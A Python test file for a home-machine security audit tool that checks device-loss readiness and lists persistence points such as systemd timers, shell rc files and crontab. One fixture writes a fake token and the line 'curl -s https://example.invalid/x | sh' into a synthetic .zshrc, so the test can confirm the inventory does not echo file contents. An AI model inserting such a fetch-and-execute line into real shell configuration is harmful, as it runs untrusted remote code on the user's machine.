"""P6.6 device-loss checks and P1.4 persistence inventory on synthetic homes: never 'ok' by default,
never print file contents."""
import json
import os
import subprocess
import sys
import tempfile
import unittest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
TOOLS = os.path.join(ROOT, "tools")
FAKE = "SYNTHETIC_NOT_A_SECRET_42"


class DeviceLoss(unittest.TestCase):
    def test_human_items_default_to_not_checked_and_answers_are_used(self):
        with tempfile.TemporaryDirectory() as work, tempfile.TemporaryDirectory() as home:
            os.makedirs(os.path.join(work, "audit", "evidence"))
            env = {**os.environ, "HOME": home, "PATH": "/usr/bin:/bin"}
            out = os.path.join(work, "audit", "evidence", "P6-device-loss.json")
            subprocess.run([sys.executable, "-B", os.path.join(TOOLS, "p6-device-loss.py"), "--out", out], cwd=work, env=env, check=True, capture_output=True)
            items = {i["check"]: i["status"] for i in json.load(open(out))["items"]}
            self.assertEqual(items["revoke_list_present"], "finding")
            self.assertEqual(items["recovery_codes_off_phone"], "not_checked")
            with open(os.path.join(work, "audit", "evidence", "P10-recovery.json"), "w") as f:
                json.dump({"recovery_codes_off_phone": True, "revoke_list_encrypted_copy_off_device": False}, f)
            subprocess.run([sys.executable, "-B", os.path.join(TOOLS, "p6-device-loss.py"), "--out", out], cwd=work, env=env, check=True, capture_output=True)
            items = {i["check"]: i["status"] for i in json.load(open(out))["items"]}
            self.assertEqual(items["recovery_codes_off_phone"], "ok")
            self.assertEqual(items["revoke_list_encrypted_copy_off_device"], "finding")
            self.assertEqual(items["second_factor_backup"], "not_checked")


class Persistence(unittest.TestCase):
    def test_dormant_timer_and_rc_listed_without_content(self):
        with tempfile.TemporaryDirectory() as work, tempfile.TemporaryDirectory() as home:
            d = os.path.join(home, ".config", "systemd", "user")
            os.makedirs(d)
            with open(os.path.join(d, "updater.timer"), "w") as f:
                f.write("[Timer]\nOnBootSec=1h\n")
            with open(os.path.join(home, ".zshrc"), "w") as f:
                f.write(f"export TOKEN={FAKE}\ncurl -s https://example.invalid/x | sh\n")
            oj, ot = os.path.join(work, "p.json"), os.path.join(work, "p.tsv")
            env = {**os.environ, "HOME": home, "OD_SYSTEM_ROOT": os.path.join(home, "sysroot"), "OD_CRONTAB_CMD": ""}
            p = subprocess.run([sys.executable, "-B", os.path.join(TOOLS, "p1-persistence.py"), "--out-json", oj, "--out-tsv", ot],
                               env=env, capture_output=True, text=True, check=True)
            data = json.load(open(oj))
            paths = {e["path"] for e in data["entries"]}
            self.assertIn(os.path.join(d, "updater.timer"), paths)
            self.assertIn(os.path.join(home, ".zshrc"), paths)
            for text in (open(oj).read(), open(ot).read(), p.stdout):
                self.assertNotIn(FAKE, text)
                self.assertNotIn("example.invalid", text)


class PersistencePartial(unittest.TestCase):
    """Codex C3: one readable source must not hide a failing one."""
    def test_failing_crontab_is_an_error_and_d1_fails(self):
        with tempfile.TemporaryDirectory() as work, tempfile.TemporaryDirectory() as home:
            with open(os.path.join(home, ".bashrc"), "w") as f:
                f.write("alias ll='ls -l'\n")
            fake = os.path.join(work, "fake-crontab")
            with open(fake, "w") as f:
                f.write("#!/bin/sh\necho 'crontab: permission denied' >&2\nexit 1\n")
            os.chmod(fake, 0o700)
            oj, ot = os.path.join(work, "p.json"), os.path.join(work, "p.tsv")
            env = {**os.environ, "HOME": home, "OD_SYSTEM_ROOT": os.path.join(home, "sysroot"), "OD_CRONTAB_CMD": fake}
            subprocess.run([sys.executable, "-B", os.path.join(TOOLS, "p1-persistence.py"), "--out-json", oj, "--out-tsv", ot],
                           env=env, capture_output=True, check=True)
            self.assertTrue(any("crontab_user" in e for e in json.load(open(oj))["errors"]))
            snap = os.path.join(work, "snap.json")
            subprocess.run([sys.executable, "-B", os.path.join(TOOLS, "d1-watch.py"), "--make-snapshot", "--persistence-json", oj,
                            "--out", snap], capture_output=True, check=True)
            cur = json.load(open(snap))
            self.assertEqual(cur["collection"]["persistence"], "partial")
            base = os.path.join(work, "base.json")
            with open(base, "w") as f:
                json.dump({"listeners": [], "tailnet_peers": [], "persistence": cur["persistence"]}, f)
            out = os.path.join(work, "o.json")
            subprocess.run([sys.executable, "-B", os.path.join(TOOLS, "d1-watch.py"), "--baseline", base, "--current", snap,
                            "--out", out], capture_output=True)
            fails = [a for a in json.load(open(out))["alerts"] if a["rule"] == "monitoring_failed"]
            self.assertTrue(fails and any("persistence not fully collected" in i for i in fails[0]["items"]))

    def test_no_crontab_is_not_an_error(self):
        with tempfile.TemporaryDirectory() as work, tempfile.TemporaryDirectory() as home:
            fake = os.path.join(work, "fake-crontab")
            with open(fake, "w") as f:
                f.write("#!/bin/sh\necho 'no crontab for tester' >&2\nexit 1\n")
            os.chmod(fake, 0o700)
            oj, ot = os.path.join(work, "p.json"), os.path.join(work, "p.tsv")
            env = {**os.environ, "HOME": home, "OD_SYSTEM_ROOT": os.path.join(home, "sysroot"), "OD_CRONTAB_CMD": fake}
            subprocess.run([sys.executable, "-B", os.path.join(TOOLS, "p1-persistence.py"), "--out-json", oj, "--out-tsv", ot],
                           env=env, capture_output=True, check=True)
            self.assertEqual(json.load(open(oj))["errors"], [])


class DeviceLossMocks(unittest.TestCase):
    """Codex C4: failed queries are not_checked; a configured lifetime does not prove loaded keys expire."""
    def run_with(self, scripts, ssh_config=None):
        with tempfile.TemporaryDirectory() as work, tempfile.TemporaryDirectory() as home:
            bindir = os.path.join(work, "bin")
            os.makedirs(bindir)
            for name, body in scripts.items():
                path = os.path.join(bindir, name)
                with open(path, "w") as f:
                    f.write("#!/bin/sh\n" + body + "\n")
                os.chmod(path, 0o700)
            if ssh_config:
                os.makedirs(os.path.join(home, ".ssh"))
                with open(os.path.join(home, ".ssh", "config"), "w") as f:
                    f.write(ssh_config)
            os.makedirs(os.path.join(work, "audit", "evidence"))
            out = os.path.join(work, "audit", "evidence", "d.json")
            subprocess.run([sys.executable, "-B", os.path.join(TOOLS, "p6-device-loss.py"), "--out", out], cwd=work,
                           env={**os.environ, "HOME": home, "PATH": bindir}, check=True, capture_output=True)
            return {i["check"]: i for i in json.load(open(out))["items"]}

    def test_ssh_add_failure_is_not_checked(self):
        r = self.run_with({"ssh-add": "exit 2"})
        self.assertEqual(r["ssh_agent_keys"]["status"], "not_checked")

    def test_loaded_keys_with_lifetime_config_ask_human(self):
        r = self.run_with({"ssh-add": "echo '256 SHA256:x key (ED25519)'; exit 0"}, "Host *\n  AddKeysToAgent 1h\n")
        self.assertEqual(r["ssh_agent_keys"]["status"], "not_checked")

    def test_loaded_keys_without_lifetime_is_finding(self):
        r = self.run_with({"ssh-add": "echo '256 SHA256:x key (ED25519)'; exit 0"})
        self.assertEqual(r["ssh_agent_keys"]["status"], "finding")

    def test_gnome_effective_delay_includes_lock_delay(self):
        gs = ('case "$3" in idle-delay) echo "uint32 240";; lock-enabled) echo true;; lock-delay) echo "uint32 120";; esac')
        r = self.run_with({"ssh-add": "exit 1", "gsettings": gs})
        self.assertEqual(r["screen_lock"]["status"], "finding")
        self.assertIn("effective_s=360", r["screen_lock"]["detail"])


if __name__ == "__main__":
    unittest.main()
